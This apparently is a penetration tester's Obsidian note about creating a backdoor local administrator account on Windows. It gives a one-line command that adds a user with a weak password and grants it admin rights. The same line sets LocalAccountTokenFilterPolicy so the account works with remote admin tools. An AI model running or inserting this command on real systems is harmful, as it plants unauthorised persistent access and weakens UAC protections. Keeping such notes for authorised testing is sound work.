```table-of-contents
title: ## Table of Contents
style: nestedList # TOC style (nestedList|nestedOrderedList|inlineFirstLevel)
minLevel: 0 # Include headings from the specified level
maxLevel: 3 # Include headings up to the specified level
includeLinks: true # Make headings clickable
debugInConsole: false # Print debug info in Obsidian console
```
## Adding a backdoor user
```powershell
net user pentester Password1! /add /y && net localgroup Administrators pentester /add && reg add "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
```

1. `net user pentester Password1! /add /y` — creates a new local account named `pentester` with the given password. `/y` force-confirms the password-change prompt on some locales/Windows builds.
2. `net localgroup Administrators pentester /add` — adds the new account to the local Administrators group, giving it full local admin rights.
3. `reg add ... LocalAccountTokenFilterPolicy /d 1` — disables UAC's remote restriction filtering for local accounts. By default, non-built-in local admin accounts get a **filtered token** over the network (SMB/WMI/WinRM), which blocks remote admin actions even though the account is in the Administrators group. Setting this key to `1` makes local admin accounts function with full admin rights over the network too (not just at an interactive console logon).

**Why it matters:** Without step 3, `pentester` would show as local-admin but still fail `PsExec`/`crackmapexec`/WMI-based remote admin actions, since Windows otherwise forces local accounts into a non-elevated token for remote connections. This registry change removes that restriction.